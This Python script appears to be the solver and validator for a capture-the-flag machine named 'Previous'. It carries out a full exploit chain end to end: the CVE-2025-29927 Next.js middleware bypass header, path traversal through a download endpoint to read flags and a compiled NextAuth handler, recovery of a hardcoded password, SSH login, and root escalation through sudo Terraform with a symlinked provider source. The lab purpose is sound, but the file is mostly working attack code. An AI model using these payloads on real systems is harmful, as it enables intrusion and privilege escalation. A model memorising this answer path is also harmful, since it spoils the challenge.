import os
import re
import sys

import paramiko
import requests

BASE = os.environ.get("TARGET_URL", "http://previous.test").rstrip("/")
EXPECTED = {
    "web": os.environ["EXPECTED_WEB_FLAG"],
    "file": os.environ["EXPECTED_FILE_FLAG"],
    "user": os.environ["EXPECTED_USER_FLAG"],
    "root": os.environ["EXPECTED_ROOT_FLAG"],
}
PASSWORD = "MyNameIsJeremyAndILovePancakes"
BYPASS = {
    "x-middleware-subrequest":
        "middleware:middleware:middleware:middleware:middleware"
}


def require(condition, message):
    if not condition:
        raise RuntimeError(message)
    print("PASS: " + message)


def ssh_command(client, command, input_text=None, pty=False):
    stdin, stdout, stderr = client.exec_command(command, get_pty=pty, timeout=25)
    if input_text is not None:
        stdin.write(input_text)
        stdin.flush()
    output = stdout.read().decode(errors="replace")
    error = stderr.read().decode(errors="replace")
    status = stdout.channel.recv_exit_status()
    return status, output, error


def main():
    home = requests.get(BASE + "/", timeout=10)
    require(home.status_code == 200 and "PreviousJS" in home.text,
            "public PreviousJS landing page and ordinary navigation")

    denied = requests.get(BASE + "/docs", allow_redirects=False, timeout=10)
    require(denied.status_code in (302, 307) and "/signin" in denied.headers.get("Location", ""),
            "unauthenticated Docs access is redirected to sign-in")

    download_denied = requests.get(
        BASE + "/api/download", params={"example": "hello-world.ts"},
        allow_redirects=False, timeout=10
    )
    require(download_denied.status_code in (302, 307),
            "unauthenticated example download is protected")

    login = requests.Session()
    csrf_response = login.get(BASE + "/api/auth/csrf", timeout=10)
    require(csrf_response.status_code == 200, "NextAuth CSRF endpoint is available")
    csrf = csrf_response.json()["csrfToken"]
    login_response = login.post(
        BASE + "/api/auth/callback/credentials",
        data={
            "csrfToken": csrf,
            "username": "jeremy",
            "password": PASSWORD,
            "callbackUrl": BASE + "/docs",
            "json": "true",
        },
        headers={"X-Auth-Return-Redirect": "1"},
        allow_redirects=False,
        timeout=10,
    )
    require(login_response.status_code == 200 and
            any("session-token" in name for name in login.cookies.keys()),
            "real NextAuth Credentials login issues a session")
    authenticated_docs = login.get(BASE + "/docs", timeout=10)
    require(authenticated_docs.status_code == 200 and "Getting started" in authenticated_docs.text,
            "authenticated user can browse the real Docs portal")

    bypassed_docs = requests.get(BASE + "/docs/examples", headers=BYPASS, timeout=10)
    require(bypassed_docs.status_code == 200 and EXPECTED["web"] in bypassed_docs.text,
            "CVE-2025-29927 middleware bypass reaches the protected Examples page and Flag 1")

    normal_example = requests.get(
        BASE + "/api/download", params={"example": "hello-world.ts"},
        headers=BYPASS, timeout=10
    )
    require(normal_example.status_code == 200 and b"app.start()" in normal_example.content,
            "normal example download returns the actual example file")

    file_flag = requests.get(
        BASE + "/api/download",
        params={"example": "../../.next/server/pages/api/auth/flag2.txt"},
        headers=BYPASS,
        timeout=10,
    )
    require(file_flag.status_code == 200 and file_flag.text.strip() == EXPECTED["file"],
            "download traversal reads the adjacent flag2.txt and returns Flag 2")

    handler = requests.get(
        BASE + "/api/download",
        params={"example": "../../.next/server/pages/api/auth/[...nextauth].js"},
        headers=BYPASS,
        timeout=10,
    )
    require(handler.status_code == 200 and PASSWORD in handler.text,
            "download traversal reads the actual compiled NextAuth handler")
    match = re.search(r'ADMIN_SECRET.{0,160}?"([A-Za-z0-9!@#$%^&*()_+{}.-]+)"', handler.text)
    require(match is not None and match.group(1) == PASSWORD,
            "compiled handler reveals the credential used by the Linux account")

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        hostname="previous.test",
        port=22,
        username="jeremy",
        password=match.group(1),
        look_for_keys=False,
        allow_agent=False,
        timeout=12,
        banner_timeout=12,
        auth_timeout=12,
    )
    status, user_output, _ = ssh_command(client, "cat /home/jeremy/user.txt")
    require(status == 0 and user_output.strip() == EXPECTED["user"],
            "recovered credential authenticates over OpenSSH and retrieves the User Flag")

    protected_path = "/" + "root" + "/" + "root.txt"
    denied_root, denied_output, denied_error = ssh_command(client, "cat " + protected_path)
    require(denied_root != 0 and "Permission denied" in (denied_output + denied_error),
            "ordinary account cannot directly read the administrator's protected file")

    setup_command = (
        "mkdir -p /dev/shm/root/examples && "
        "ln -sfn " + protected_path + " /dev/shm/root/examples/hello-world.ts"
    )
    setup_status, _, _ = ssh_command(client, setup_command)
    require(setup_status == 0, "player can prepare the provider source link")

    root_command = (
        "sudo -k; "
        "TF_VAR_source_path=/dev/shm/root/examples/hello-world.ts "
        "sudo -S -p '' /usr/bin/terraform -chdir=/opt/examples apply"
    )
    root_status, root_output, root_error = ssh_command(
        client, root_command, input_text=PASSWORD + "\nyes\n", pty=True
    )
    require(root_status == 0 and "Apply complete" in root_output + root_error,
            "sudo Terraform runs the development-overridden provider with root privileges")

    owner_status, owner_output, _ = ssh_command(
        client,
        "stat -c %u /home/jeremy/docker/previous/public/examples/hello-world.ts",
    )
    require(owner_status == 0 and owner_output.strip() == "0",
            "provider-created example is owned by UID 0")

    root_response = requests.get(BASE + "/examples/hello-world.ts", timeout=10)
    require(root_response.status_code == 200 and root_response.text.strip() == EXPECTED["root"],
            "provider output is retrieved through the normal public example route as Flag 4")
    client.close()
    print("PASS: Previous four-stage real player path and all four immutable Flags verified")


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print("FAIL: " + str(exc), file=sys.stderr)
        raise
